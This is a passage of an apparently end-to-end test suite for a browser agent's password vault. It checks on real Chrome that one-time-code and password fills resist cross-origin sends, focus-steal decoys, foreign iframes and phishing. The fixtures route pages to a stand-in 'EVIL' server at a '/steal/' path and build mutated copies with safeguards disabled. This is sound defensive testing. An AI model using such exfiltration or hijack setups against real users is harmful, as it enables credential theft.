        'controlled two-step form (/two) + paired TOTP (/totp) filled via @ref and verified by server');
    }

    console.log('B-33da (主开发 r8273 / r8277): the fill of a one-time code into a field split into boxes — the truth after the ONE insert, a receipt whenever it left');
    {
      const hmac33 = (alg, k, m) => crypto.createHmac(String(alg).toLowerCase(), Buffer.from(k)).update(Buffer.from(m)).digest();
      const codeOk = (c) => T.verify(T.base32Decode(SEED_B32).bytes, String(c || ''), { now: Date.now(), window: 1, hmac: hmac33 }).ok;
      const uses = () => w.vaultAuditRaw().split('\n').filter(Boolean).map((l) => { try { return JSON.parse(l); } catch { return null; } }).filter((l) => l && l.event === 'vault-use');
      const codeOf = refusalCodeOf;
      ok(codeOf('profile: Login main (bp-x) · handle login-main · attached 5s ago [default]\nthe words [login_form_changed]\n  typed, and the field did not keep it (use receipt vr-1)') === 'login_form_changed' && codeOf('profile: Login main [default]\n') === null && codeOf('profile: a [default]\nfirst [target_not_found]\nthen [login_fill_unconfirmed]') === 'login_fill_unconfirmed',
        'B-33da (r8422): the scenes take the REFUSAL\'s own code — the last bracketed code ending a line, never the profile line\'s «[default]» the driver prints first (the box row at 4968b5f86 read «default» for every scene)');
      const fillAt = async (url, target) => {
        await run(['open', url]);
        const u0 = uses().length;
        const f = await run(['fill', target, '--vault', `${SITE}#${USER}/otp`]);
        await sleep(200);
        return { code: f.code, said: codeOf(f.err), err: String(f.err || '').slice(0, 400), uses: uses().slice(u0).map((l) => l.outcome) };
      };
      const scene6 = async () => { pages.clear(); const r = await fillAt(`${SITE}/split6`, '#b0'); const got = await until(() => pages.received().find((x) => x.path === '/done/split6'), 6000); return { ...r, sent: !!got, codeOk: !!got && codeOk(got.body.code) }; };
      // r8422: the scene sends to a destination of ITS OWN — the same loopback server under another name (away.localhost) — so the
      // cross-origin notice it raises (one per profile, site and destination) is its own, never L1's (the box row at 4968b5f86: this
      // scene spent L1's notice by sending to EVIL itself first); its notice is counted here: the person is told
      const AWAY = EVIL.replace('127.0.0.1', 'away.localhost');
      const sceneAway = async () => {
        pages.clear(); evilPages.clear();
        const fy0 = w.fy.length;
        const r = await fillAt(`${SITE}/split6-away?dest=${encodeURIComponent(AWAY)}`, '#b0');
        const blocked = await until(() => pages.received().find((x) => x.path === '/done/split6-away-blocked' || x.path === '/done/split6-away-sent'), 6000);
        await sleep(300);
        const notices = w.fy.slice(fy0).filter((x) => x.it?.kind === 'notice' && /Blocked a cross-origin request/.test(x.it?.text || '')).length;
        return { ...r, away: AWAY !== EVIL, notices, pageSaid: blocked ? blocked.path : null, evilGot: evilPages.received().filter((x) => /\/steal\/split6/.test(x.path)).length };
      };
      const sceneClears = async () => fillAt(`${SITE}/clears`, '#cc');
      const sceneLone = async () => { pages.clear(); const r = await fillAt(`${SITE}/lone-submit`, '#lc'); const got = await until(() => pages.received().find((x) => x.path === '/done/lone'), 6000); return { ...r, sent: !!got, codeOk: !!got && codeOk(got.body.code) }; };
      const s6 = await scene6();
      ok((s6.code === 0 || s6.said === 'login_fill_unconfirmed') && s6.said !== 'login_form_changed' && !/wiped and refused/.test(s6.err) && s6.sent && s6.codeOk && s6.uses.some((o) => o === 'filled' || o === 'filled-unconfirmed'),
        'B-33da (1): SIX BOXES with auto-advance and auto-submit to the SAME site — the ONE insert into the first box; the page spreads, moves on and signs in with the code; the fill answers «filled» (the GROUP judged: the boxes hold the value) or «typed, not confirmed» — never «wiped and refused»; a receipt', s6);
      const sA = await sceneAway();
      ok(sA.away && sA.said !== 'login_form_changed' && !/wiped and refused/.test(sA.err) && sA.evilGot === 0 && sA.pageSaid === '/done/split6-away-blocked' && sA.uses.length >= 1 && sA.notices === 1,
        'B-33da (2): the same boxes submitting to ANOTHER site (a destination of the scene\'s own) — the fence\'s verdict unchanged (the other site received nothing; the page\'s own send was blocked); the fill never says «wiped and refused»; a receipt; the person told: ONE cross-origin notice of its own', sA);
      const sC = await sceneClears();
      ok(sC.said === 'login_form_changed' && /value was typed/.test(sC.err) && /empty now/.test(sC.err) && /may have read it/.test(sC.err) && !/wiped and refused/.test(sC.err) && sC.uses.includes('filled-wiped'),
        'B-33da (3): a field that truly CLEARS what it is given — the VERIFIED refusal, the wipe verified (the field stands in the same document and reads empty), its words true (r8331: typed, not kept, empty now, the page may have read it — never «wiped and refused»); the receipt says «filled-wiped»', sC);
      const sL = await sceneLone();
      ok(sL.said === 'login_fill_unconfirmed' && /same site|still on/.test(sL.err) && sL.sent && sL.codeOk && sL.uses.includes('filled-unconfirmed'),
        'B-33da (4): ONE box for the whole code that moves on BY ITSELF at its last character — typed, NOT confirmed, on the same site: read the page (never «wiped and refused»); the page signed in with the code; the receipt says «filled-unconfirmed»', sL);
      // THE REDS — each fill copy on the real Chrome through a dialogs copy of its own (the suite's swap)
      const LFR = 'src/server/browser-login-fill.js', BDR = 'src/server/browser-dialogs.js';
      const lfSrc = fs.readFileSync(path.join(REPO, LFR), 'utf8'), bdSrc33 = fs.readFileSync(path.join(REPO, BDR), 'utf8');
      const redDialogs = (tag, lfText) => MUT.load(BDR, editAnchor(bdSrc33, "require('./browser-login-fill.js')", `require(${JSON.stringify(MUT.write(LFR, lfText, tag))})`, BDR), `${tag}-dialogs`);
      const RED_NOSPLIT = redDialogs('b33da-no-group', editAnchor(lfSrc, '      split = splitForValue(gf, val.length);', '      split = false;', LFR));
      const RED_NOVERIFY = redDialogs('b33da-wipe-unverified', editAnchor(lfSrc, "      if (fin && why !== 'field_gone') { try { wiped = await evalInWorld(send, ctxId, verifyWipedExpr(split)); } catch { wiped = null; } }", "      wiped = { verified: false, why: 'not_empty' };", LFR));
      const RED_TODAY = redDialogs('b33da-today-words', editAnchor(lfSrc, "      if (!wiped || wiped.verified !== true) {\n        return { ok: false, code: 'login_fill_unconfirmed', why: wiped && wiped.why ? wiped.why : why,", "      if (false) {\n        return { ok: false, code: 'login_fill_unconfirmed', why: wiped && wiped.why ? wiped.why : why,", LFR));
      const fillRed = async (tag, Mod, scene) => {
        w.dialogs.disarm(w.prof.id, `b33da-red-${tag}`);
        const dR = Mod.create({ keeper: w.kk, log: { warn() {}, log() {} }, leaseCountOf: () => 1, holdersOf: () => w.holdersRef.list, logins: w.logins, conversationOf: () => ({ cid: 'conv-1', name: 'Chat main' }) });
        await dR.arm(w.prof.id); w.swapDialogs(dR);
        try { return await scene(); } finally { try { dR.disarm(w.prof.id, `b33da-red-${tag}-end`); } catch { } w.swapDialogs(w.dialogs); await w.dialogs.arm(w.prof.id); await run(['open', `${SITE}/plain`]); }
      };
      const r6 = await fillRed('no-group', RED_NOSPLIT, scene6);
      ok(r6.said === 'login_form_changed' && r6.sent && r6.codeOk, 'RED (the group not judged — today\'s finalize): the refusal while the page signed in with the code — the leg (1) above is red on it', r6);
      const rC = await fillRed('wipe-unverified', RED_NOVERIFY, sceneClears);
      ok(rC.said === 'login_fill_unconfirmed', 'RED (a wipe that is not verified): the clearing field answers «typed, not confirmed» — the leg (3) above is red on it', rC);
      // r8322: a widget that took the code, emptied its box and removed it — the WITNESS of input saw it: typed, not confirmed, a receipt
      const sceneTake = async () => { pages.clear(); const r = await fillAt(`${SITE}/take-empty-replace`, '#tc'); const got = await until(() => pages.received().find((x) => x.path === '/done/take-empty'), 6000); return { ...r, sent: !!got, codeOk: !!got && codeOk(got.body.code) }; };
      const sT = await sceneTake();
      ok(sT.said === 'login_fill_unconfirmed' && sT.sent && sT.codeOk && sT.uses.includes('filled-unconfirmed') && !/wiped and refused/.test(sT.err),
        'B-33da (r8322): a widget that TAKES the code, EMPTIES its box and REMOVES it — the witness of input saw it land: typed, not confirmed, with its receipt (never the refusal); the page signed in with the code', sT);
      const RED_NOWITNESS = redDialogs('b33da-no-witness', editAnchor(lfSrc, '    try { witnessSet = (await evalInWorld(send, ctxId, INPUT_WITNESS_EXPR)) === true; } catch { witnessSet = false; }', '    witnessSet = true;', LFR));
      const rT = await fillRed('no-witness', RED_NOWITNESS, sceneTake);
      ok(rT.said === 'login_form_changed' && rT.sent && !rT.uses.length, 'RED (the witness cut): the widget\'s emptied, removed box reads as «nothing landed» — the release\'s refusal and no use on the record while the page signed in with the code — the leg above is red on it', rT);
      const rL = await fillRed('today-words', RED_TODAY, sceneLone);
      ok(rL.said === 'login_form_changed' && rL.sent, 'RED (today\'s words after the insert): the lone box that moved on answers the refusal while the page signed in — the leg (4) above is red on it', rL);
    }

    console.log('② Non-navigating SPA submit (`/spa`) wipes residual password, lifts 409 fence, and sends Network.disable (`Ruling 4` + `m2`)');
    {
      pages.clear();
      await run(['open', `${SITE}/spa`]);
      const sentSpa0 = w.cdpSent.length;
      await run(['fill', '#su', '--vault', `${SITE}#${USER}/user`]);
      await run(['fill', '#sp', '--vault', `${SITE}#${USER}/password`]);
      await run(['click', '#sgo']);
      const gotSpa = await until(() => pages.received().find((x) => x.path === '/done/spa'));
      await until(() => w.dialogs.liveFillVerdictFor({ profileId: w.prof.id, browserKey: 'bk-0000f1a1' }, { verb: 'eval', argv: ['eval', '1'] }).ok, 6000);
      const sentNetDis = w.cdpSent.slice(sentSpa0).filter((c) => c.method === 'Network.disable').length;
      await sleep(30);
      const recvMarkAfterLift = w.cdpRecv.length;
      const afterEval = await run(['eval', "fetch('/same/after-lift', { method: 'POST', body: 'ping=1' }).then(() => document.querySelector('#sp').value)"]);
      const gotAfterLift = await until(() => pages.received().find((x) => x.path === '/same/after-lift'));
      await sleep(30);
      const netEventsAfterLift = w.cdpRecv.slice(recvMarkAfterLift).filter((m) => /^Network\./.test(m.method)).length;
      ok(Boolean(gotSpa) && gotSpa.body.username === USER && gotSpa.body.password === PW
        && afterEval.code === 0 && afterEval.out.trim().replace(/^"(.*)"$/, '$1') === '',
        'RULING 4: SPA fetch receives input.value, then Hub wipes #sp.value === "" and lifts 409 fence',
        { gotSpa: Boolean(gotSpa), afterEval: afterEval.out.trim() });
      ok(sentNetDis >= 1 && Boolean(gotAfterLift) && netEventsAfterLift === 0,
        'm2 on real Chrome: lifting the live-fill fence sends Network.disable and delivers 0 Network.* events to hub on subsequent XHR',
        { sentNetDis, gotAfterLift: Boolean(gotAfterLift), netEventsAfterLift });
    }

    console.log('③ `new:<site>#bob/password --generate` + L2 real Chrome clicks on `.vw-login-confirm` & `.vw-login-discard` (`Ruling 1 & 5`)');
    let PW_BOB = '', PW_BOB_CHG1 = '', PW_BOB_CHG2 = '', PW_CAROL_1 = '', PW_CAROL_2 = '';
    {
      pages.clear();
      await run(['open', `${SITE}/register`]);
      await run(['fill', '#ru2', 'bob']);
      const gen = await run(['fill', '#rpw', '--vault', `new:${SITE}#bob/password`, '--generate']);
      const bobName = BL.entryName(SITE, 'bob');
      const bobRec = recOf(bobName);
      if (!bobRec) ok(false, '③ the generated registration left NO record of bob in the vault (its fill\'s answer)', { gen: String((gen && (gen.err || gen.out)) || '').trim().slice(0, 300) });
      PW_BOB = bobRec?.pending?.password || '';
      const confFill = await run(['fill', '#rcpw', '--vault', `${SITE}#bob/password`]);
      await run(['click', '#rgo2']);
      const gotReg = await until(() => pages.received().find((x) => x.path === '/done/register'));
      const pCards = w.fy.filter((x) => x.status === 'open' && x.it?.action?.type === 'save-login' && x.it?.action?.pending === 'register');
      ok(gen.code === 0 && confFill.code === 0 && PW_BOB.length === 24 && bobRec?.current === null && bobRec?.pending?.kind === 'register'
        && Boolean(gotReg) && gotReg.body.password === PW_BOB && gotReg.body.confirm === PW_BOB && pCards.length === 1,
        'RULING 1 & 5: `new:... --generate` seals 24-char pending:"register", `/password` fills pending while current===null, and ONE Confirm/Discard card is filed');
      const cf = w.logins.confirmOwn(bobName, { rev: bobRec?.rev, who: 'owner' });
      const bobConfirmed = recOf(bobName);
      ok(cf.ok && bobConfirmed?.current?.password === PW_BOB && bobConfirmed?.pending === null && pCards[0].status === 'done',
        'RULING 1: owner Confirm promotes pending -> current and resolves For-you card');

      // L2 on REAL Chrome: `--generate` password change (`rev >= 2`) -> real Chrome clicks `.vw-login-discard` & `.vw-login-confirm` in Vault window UI
      await run(['open', `${SITE}/register`]);
      const genChg1 = await run(['fill', '#rpw', '--vault', `${SITE}#bob/password`, '--generate']);
      const bobChg1Rec = recOf(bobName);
      PW_BOB_CHG1 = bobChg1Rec?.pending?.password || '';
      await run(['open', `${w.apiUrl}/vault-ui-test`]);
      await until(async () => {
        const ev = await w.cli(['eval', "Boolean(document.querySelector('div[data-user=\"bob\"] .vw-login-discard'))"]);
        return ev.out.trim() === 'true';
      });
      await run(['click', 'div[data-user="bob"] .vw-login-discard']);
      const discDone = await until(() => {
        const r = recOf(bobName);
        return r && r.pending === null ? r : null;
      });
      ok(genChg1.code === 0 && (bobChg1Rec?.rev ?? 0) >= 2 && Boolean(discDone) && discDone.current?.password === PW_BOB && discDone.pending === null,
        'L2 on real Chrome: clicking .vw-login-discard on rev>=2 password change clears pending without card_changed',
        { sealedRev: bobChg1Rec?.rev, afterRev: discDone?.rev });

      await run(['open', `${SITE}/register`]);
      const genChg2 = await run(['fill', '#rpw', '--vault', `${SITE}#bob/password`, '--generate']);
      const bobChg2Rec = recOf(bobName);
      PW_BOB_CHG2 = bobChg2Rec?.pending?.password || '';
      await run(['open', `${w.apiUrl}/vault-ui-test`]);
      await until(async () => {
        const ev = await w.cli(['eval', "Boolean(document.querySelector('div[data-user=\"bob\"] .vw-login-confirm'))"]);
        return ev.out.trim() === 'true';
      });
      await run(['click', 'div[data-user="bob"] .vw-login-confirm']);
      const confDone = await until(() => {
        const r = recOf(bobName);
        return r && r.pending === null ? r : null;
      });
      ok(genChg2.code === 0 && (bobChg2Rec?.rev ?? 0) >= 4 && Boolean(confDone)
        && confDone.current?.password === PW_BOB_CHG2 && confDone.previous?.password === PW_BOB && confDone.pending === null,
        'L2 on real Chrome: clicking .vw-login-confirm on rev>=2 password change promotes candidate -> current and rotates old current -> previous');

      // L2 on REAL Chrome: re-registration after floor rise (`carol` discard -> re-register at `rev >= 2` -> click `.vw-login-confirm`)
      const carolName = BL.entryName(SITE, 'carol');
      await run(['open', `${SITE}/register`]);
      await run(['fill', '#rpw', '--vault', `new:${SITE}#carol/password`, '--generate']);
      PW_CAROL_1 = recOf(carolName)?.pending?.password || '';
      await run(['open', `${w.apiUrl}/vault-ui-test`]);
      await until(async () => (await w.cli(['eval', "Boolean(document.querySelector('div[data-user=\"carol\"] .vw-login-discard'))"])).out.trim() === 'true');
      await run(['click', 'div[data-user="carol"] .vw-login-discard']);
      await until(() => !w.eng.hasEntry(carolName));
      await run(['open', `${SITE}/register`]);
      await run(['fill', '#rpw', '--vault', `new:${SITE}#carol/password`, '--generate']);
      const carolRec2 = recOf(carolName);
      PW_CAROL_2 = carolRec2?.pending?.password || '';
      await run(['open', `${w.apiUrl}/vault-ui-test`]);
      await until(async () => (await w.cli(['eval', "Boolean(document.querySelector('div[data-user=\"carol\"] .vw-login-confirm'))"])).out.trim() === 'true');
      await run(['click', 'div[data-user="carol"] .vw-login-confirm']);
      const carolConf2 = await until(() => {
        const g = w.eng.secretGet(carolName);
        const r = g.ok && g.value ? BL.recordOf(g.value.toString('utf8')) : null;
        return r && r.pending === null && r.current ? r : null;
      });
      ok((carolRec2?.rev ?? 0) >= 2 && Boolean(carolConf2) && carolConf2.current?.password === PW_CAROL_2,
        'L2 on real Chrome: re-registration after loginRevFloor rise (rev>=2) confirms cleanly via .vw-login-confirm click');
    }

    console.log('④ Origin/field gates & accidental-leak/phishing fences on REAL Chrome: L5+N5 focus guards, iframe, plain input, L4 two-tab @ref, phishing, L1+N4 accidental-leak caps, N2 3000-row AX, N1 hold, SHAPE S restart (held until it navigates; an unlock changes nothing), M1 0-CDP lock');
    {
      // L5 + N5 + Ruling 5a (Ruling A accidental focus-steal guard): Focus steal (`sync`, `queueMicrotask`, `setTimeout(..., 0)`, `MutationObserver` stripping `inert`) to `<input id="decoy" type="text">` on REAL Chrome!
      for (const mode of ['sync', 'microtask', 'timeout', 'mo-inert']) {
        await run(['open', `${SITE}/hijack-async?mode=${mode}`]);
        const ins0 = w.cdpSent.filter((c) => c.method === 'Input.insertText').length;
        const hj = await run(['fill', '#trap', '--vault', `${SITE}#${USER}/password`]);
        const ins1 = w.cdpSent.filter((c) => c.method === 'Input.insertText').length;
        const hjEval = await run(['eval', "JSON.stringify({ trap: document.getElementById('trap').value, decoy: document.getElementById('decoy').value, log: window.__decoyLog })"]);
        let parsedHj = null;
        try {
          const rawOut = hjEval.out.trim();
          const unwrapped = rawOut.startsWith('"') ? JSON.parse(rawOut) : rawOut;
          parsedHj = typeof unwrapped === 'string' ? JSON.parse(unwrapped) : unwrapped;
        } catch { parsedHj = null; }
        ok(hj.code === 1 && /\[login_form_changed\]/.test(hj.err) && ins1 === ins0
          && Boolean(parsedHj) && parsedHj.trap === '' && parsedHj.decoy === '' && Array.isArray(parsedHj.log) && parsedHj.log.length === 0,
          `L5 + N5 (${mode}): focus/inert hijack to <input type="text"> decoy refused [login_form_changed] on real Chrome with 0 Input.insertText and 0 decoy chars/events`,
          { mode, err: hj.err.trim(), insDelta: ins1 - ins0, parsedHj });
      }

      // Iframe (`/framed`) — Ruling 5b
      await run(['open', `${SITE}/framed`]);
      const snapF = await run(['snapshot', '-i']);
      const childPwRef = findRef(snapF.out, /Password/i);
      const frHost = await run(['fill', '#fhost', '--vault', `${SITE}#${USER}/password`]);
      const frChild = childPwRef ? await run(['fill', childPwRef, '--vault', `${SITE}#${USER}/password`]) : { code: 1, err: '[login_in_frame]' };
      // B-5f2e (主开发 r5720 / r5723; r5653 law 9 — the law moved, restated here): a field in a child frame by its REF takes THE FRAME's OWN
      // ROAD, judged by that frame's own origin — /framed's child (/one) is of the login's OWN site, so it is filled (the frame shares the
      // tab's process: the page's focus asked before and after the typing), and the person submits; the <iframe> element stays refused
      ok(frHost.code === 1 && /\[login_in_frame\]/.test(frHost.err) && !!childPwRef && frChild.code === 0 && frChild.out.includes(`in a frame of ${SITE}; the user presses its sign-in in the live view`),
        'RULING 5b + B-5f2e: an <iframe> element selector refused [login_in_frame]; a child frame of the login\'s OWN site by @ref takes the frame road — filled by the frame\'s own origin, the person submits',
        { childPwRef, frHost: frHost.err.trim(), frChild: (frChild.out || frChild.err || '').trim().slice(0, 300) });
      await run(['open', `${SITE}/plain`]);   // (the frame's fill ends with the page: the lock lifts for the legs below)
      ok(!/\[frame_other_site\]/.test(snapF.err), 'B-5f2e CONTROL: a frame of the page\'s own site (/framed — the driver lists its fields) is never said as another site\'s', { err: snapF.err.trim().slice(0, 400) });

      // ── B-5f2e LINE 2 (the coordinator's ruling 2026-11-19 20:18Z) — A FRAME OF ANOTHER SITE SAID BY NAME, on the real Chrome: the
      // stand-in frames a sign-in form from idp.example.com (another SITE than 127.0.0.1: the suite's one resolver rule maps it to this server), so Chrome runs
      // it in a process of its own. The watch must SEE its target with its parent (round 2's question) — else no sentence is true.
      {
        // ONE resolver rule (the driver cuts its args at every comma — src/browser-verbs.js driverArgsList): idp.example.com is
        // another SITE than 127.0.0.1 under the rule the suite already has
        const XS = SITE.replace('127.0.0.1', 'idp.example.com');
        const XO = new URL(XS).origin;
        await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS + '/xsignin')}`]);
        // the frame's hello reaching the page, waited for (bounded) — a slow box is never read as «the frame never loaded»
        const loaded = (await until(async () => { const r = await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]); return /idp\.example\.com/.test(r.out) ? r : null; }, 20000, 300))
          || await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]);
        ok(/idp\.example\.com/.test(loaded.out), 'B-5f2e: the stand-in ran — the frame from another site LOADED (its hello reached the page)', { out: loaded.out.trim() });
        const heard = w.cdpRecv.filter((x) => x.frame && /\/xsignin/.test(String(x.frame.url || '')));
        console.log('B-5f2e ROUND 2 ' + JSON.stringify(heard.slice(0, 4).map((x) => x.frame)));
        ok(heard.length > 0 && heard.some((x) => typeof x.frame.parent === 'string' && x.frame.parent.length > 0),
          'B-5f2e ROUND 2: the watch HEARD the frame\'s target (Target.targetCreated, type iframe) WITH ITS PARENT (parentFrameId) on this Chrome — no call of ours', heard.slice(0, 4).map((x) => x.frame));
        // r150 (2026-11-20) — MEASURED on this box (agent-browser 0.38.2, Chrome 151): the driver's snapshot LISTS this frame's fields under
        // its Iframe, and a fill / a click BY REF lands in it. The note must say what is TRUE FOR THE REPLY it rides — the words are
        // browser-stuck's own, by kind; never that the driver cannot see or type into the frame (2.369.413 said so: false)
        const STK = require(path.join(REPO, 'src/browser-stuck.js'));
        const said = (r, kind) => r.err.includes(`note: ${STK.otherSiteFrameText([XO], null, { kind })} [frame_other_site]`);
        const never = (r) => !/cannot see or type|cannot see|cannot reach/.test(r.err);   // stale-pins: kept — an absence check (the false sentence must not come back)
        const snapX = await run(['snapshot', '-i']);
        const uR = findRef(snapX.out, /Account/i), pR = findRef(snapX.out, /Password/i), gR = findRef(snapX.out, /Continue/i);
        ok(snapX.code === 0 && !!uR && !!pR && !!gR && said(snapX, 'listed') && !said(snapX, 'unlisted') && never(snapX),
          'B-5f2e (r150): snapshot -i on the page — the driver LISTS the frame\'s fields (Account, the secret box, Continue, each with its ref), and the note says so: fill and press them BY THEIR REFS, the vault does not fill there [frame_other_site]', { err: snapX.err.trim().slice(0, 700), out: snapX.out.slice(0, 400) });
        const fillX = await run(['fill', '#xu', 'alice-x']);
        ok(fillX.code !== 0 && /Element not found/.test(fillX.out + fillX.err) && said(fillX, 'selector') && never(fillX), 'B-5f2e (r150): a fill by a PAGE SELECTOR of the frame\'s field — the driver\'s «Element not found», then the recipe: the field\'s ref from snapshot -i', { err: fillX.err.trim().slice(0, 600) });
        const frameX = await run(['frame', '#xidp']);
        ok(frameX.code !== 0 && /Frame not found/.test(frameX.out + frameX.err) && said(frameX, 'selector') && never(frameX), 'B-5f2e (r150): the driver\'s `frame <css>` — «Frame not found», then the recipe: the field\'s ref', { err: frameX.err.trim().slice(0, 600) });
        // THE THREE ACTS BY REF LAND IN THE STAND-IN FRAME (measure 3 made a judging leg): the frame answers itself — on its button's click it
        // posts the LENGTHS of the two values to the page (never the values)
        const fillR = uR ? await run(['fill', uR, 'alice-ref']) : { code: 1, out: '', err: 'no ref' };
        const valR = uR ? await run(['get', 'value', uR]) : { code: 1, out: '', err: 'no ref' };
        const fillS = pR ? await run(['fill', pR, 'stand-pw']) : { code: 1, out: '', err: 'no ref' };   // a stand-in word (8 characters), never a credential
        const click = gR ? await run(['click', gR]) : { code: 1, out: '', err: 'no ref' };
        const ticket = (await until(async () => { const r = await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]); return /t-9-8/.test(r.out) ? r : null; }, 10000, 300))
          || await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]);
        ok(fillR.code === 0 && valR.code === 0 && /^alice-ref\s*$/.test(valR.out) && fillS.code === 0 && click.code === 0 && /t-9-8/.test(ticket.out),
          'B-5f2e (r150): BY REF the agent types into the frame of another site and presses its button — the Account box reads «alice-ref», and the frame\'s own ticket carries both lengths (9, 8)', { fillR: fillR.code, val: valR.out.trim(), fillS: fillS.code, click: click.code, ticket: ticket.out.trim() });
        const vaultX = await run(['fill', '#xp', '--vault', `${SITE}#${USER}/password`]);
        ok(vaultX.code !== 0 && /\[(target_not_found|login_in_frame)\]/.test(vaultX.err) && vaultX.err.includes(STK.otherSiteFrameText([XO], null, { kind: 'vault' })) && !/top-level tab/.test(vaultX.err) && never(vaultX),
          'B-5f2e (r150, r5720): the vault fill by CSS — refused, saying only what is true of the vault: it fills a frame\'s own site\'s login by the field\'s ref, never a page selector', { err: vaultX.err.trim().slice(0, 600) });
        const vaultR = pR ? await run(['fill', pR, '--vault', `${SITE}#${USER}/password`]) : { code: 1, err: '[login_in_frame]' };
        ok(vaultR.code !== 0 && /\[login_phishing\]/.test(vaultR.err) && vaultR.err.includes(`the frame the field sits in is on ${XO}`) && never(vaultR),
          'B-5f2e (r150, r5720): the vault fill BY REF of the frame\'s secret box with the TOP page\'s login — judged by THE FRAME\'s own origin: refused [login_phishing], nothing filled', { err: String(vaultR.err).trim().slice(0, 600) });
        // THE OTHER CASE: a frame of another site whose page has NO field — the listing shows the Iframe and nothing under it ⇒ «not listed»
        await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS + '/xnote')}`]);
        await until(async () => { const r = await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]); return /idp\.example\.com/.test(r.out) ? r : null; }, 20000, 300);
        const snapN = await run(['snapshot', '-i']);
        ok(snapN.code === 0 && !findRef(snapN.out, /Account/i) && said(snapN, 'unlisted') && !said(snapN, 'listed') && never(snapN),
          'B-5f2e (r150): a frame of another site with NO field — its listing holds nothing under the Iframe, and the note says its fields are NOT listed (never «fill them by ref»)', { err: snapN.err.trim().slice(0, 600), out: snapN.out.slice(0, 300) });
        await run(['frame', 'main']);
        await run(['open', `${SITE}/plain`]);
        const snapP = await run(['snapshot', '-i']);
        ok(snapP.code === 0 && !/\[frame_other_site\]/.test(snapP.err), 'B-5f2e: the tab moved to a page with no such frame ⇒ the sentence is gone (the old page\'s frames are not said)', { err: snapP.err.trim().slice(0, 400) });
      }

      // ── B-5f2e (主开发 r5720 / r5723): THE FRAME's OWN ROAD on the real Chrome — the vault fills a sign-in inside ANOTHER SITE's frame,
      // matched by THAT frame's own origin as the browser states it; the person presses its sign-in. The frame's site is idp.localhost
      // (another SITE than 127.0.0.1, so Chrome runs it in a process of its own; a .localhost host is a secure origin by the vault's rule).
      {
        const XS5 = SITE.replace('127.0.0.1', 'idp.localhost');
        const XO5 = new URL(XS5).origin;
        const XQ5 = SITE.replace('127.0.0.1', 'idq.localhost');
        const XUSER = 'frame-user@example.test';
        const XPW = pwOf('frame-pw');
        ok(w.logins.addOwn({ origin: XO5, username: XUSER, password: XPW }).ok && w.logins.grant(`web-login:${XO5}#${XUSER}`, 'any-account', 'session:conv-1').ok, 'B-5f2e frame road: the owner sealed a login of the FRAME\'s own site (idp.localhost) and granted it to the conversation');
        const helloOf = async (want) => (await until(async () => { const r = await run(['eval', "(document.getElementById('got') || {}).textContent || ''"]); return want.test(r.out) ? r : null; }, 20000, 300)) || { out: '' };
        const own = await (async () => {   // the PERSON's stand-in: a client of the suite's own on the browser (never the agent's driver, never the hub's watch)
          const ep = await w.kk.cdpEndpointFor(w.prof.id); const ws = new WSBase(ep.url); await new Promise((r) => ws.once('open', r));
          let seq = 0; const pend = new Map(); ws.on('message', (raw) => { try { const m = JSON.parse(String(raw)); if (m && m.id && pend.has(m.id)) { const fn = pend.get(m.id); pend.delete(m.id); fn(m); } } catch { } });
          const send = (method, params = {}, sessionId = undefined) => new Promise((r) => { const id = ++seq; pend.set(id, r); ws.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) })); setTimeout(() => { if (pend.delete(id)) r({ timeout: true }); }, 5000); });
          const frameEval = async (urlPart, expression) => { const t = ((await send('Target.getTargets')).result?.targetInfos || []).find((x) => x.type === 'iframe' && String(x.url || '').includes(urlPart)); if (!t) return { none: true }; const a = await send('Target.attachToTarget', { targetId: t.targetId, flatten: true }); const sid = a.result && a.result.sessionId; const r = sid ? await send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true }, sid) : null; if (sid) await send('Target.detachFromTarget', { sessionId: sid }); return { value: r && r.result && r.result.result ? r.result.result.value : undefined }; };
          return { send, frameEval, close: () => { try { ws.close(); } catch { } } };
        })();
        try {
          await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS5 + '/xsignin-post')}`]);
          const hello = await helloOf(/idp\.localhost/);
          const snap5 = await run(['snapshot', '-i']);
          const uR5 = findRef(snap5.out, /Account/i), pR5 = findRef(snap5.out, /Password/i), gR5 = findRef(snap5.out, /Continue/i);
          ok(/idp\.localhost/.test(hello.out) && !!uR5 && !!pR5 && !!gR5, 'B-5f2e frame road: the stand-in frame of another site loaded and its fields are listed with their refs', { hello: hello.out.trim(), uR5, pR5, gR5 });
          // ① THE MATCH: the frame's own origin is the login's — the account and the password are filled by ref, the receipt names the frame's page
          const fp5 = await run(['fill', pR5, '--vault', `${XO5}#${XUSER}/password`]);   // (r5747 (e): the password FIRST — the lock it arms admits the account's vault fill into the same frame)
          const fu5 = await run(['fill', uR5, '--vault', `${XO5}#${XUSER}/user`]);
          ok(fu5.code === 0 && fp5.code === 0 && fp5.out.includes(`in a frame of ${SITE}; the user presses its sign-in in the live view`) && /Receipt vr-[0-9a-f]{12}\./.test(fp5.out) && !fp5.out.includes(XPW) && !fp5.err.includes(XPW),
            'B-5f2e ① THE FRAME ROAD: `fill @ref --vault` of the frame\'s own site fills its password, then its account (r5747 (e): either order) — the receipt says the frame\'s page and that the user presses its sign-in; zero secret in output', { fu: fu5.out.trim().slice(0, 300), fp: fp5.out.trim().slice(0, 300), err: fp5.err.trim().slice(0, 300) });
          const typed = await own.frameEval('/xsignin-post', "document.getElementById('xu2').value + ':' + document.getElementById('xp2').value.length");
          ok(typed.value === `${XUSER}:${XPW.length}`, 'B-5f2e ①: the frame\'s own fields hold the account and a password of the login\'s length (read by the person\'s stand-in, the value never printed)', { got: String(typed.value || '').replace(/:\d+$/, ':<len>') });
          // ② THE PERSON SUBMITS: every act of the agent's that could submit in the tab waits, by name, saying what for and for how long at most
          const ck5 = await run(['click', gR5]); const pr5 = await run(['press', 'Enter']); const ev5 = await run(['eval', '1']); const sn5 = await run(['snapshot', '-i']); const wf5 = await run(['wait', '--fn', 'true']);
          ok([ck5, pr5, ev5, sn5, wf5].every((r) => r.code !== 0 && /\[login_frame_person_submits\]/.test(r.err) && /at most \d+ more minutes?/.test(r.err) && r.err.includes(XO5) && !r.err.includes(XPW)),
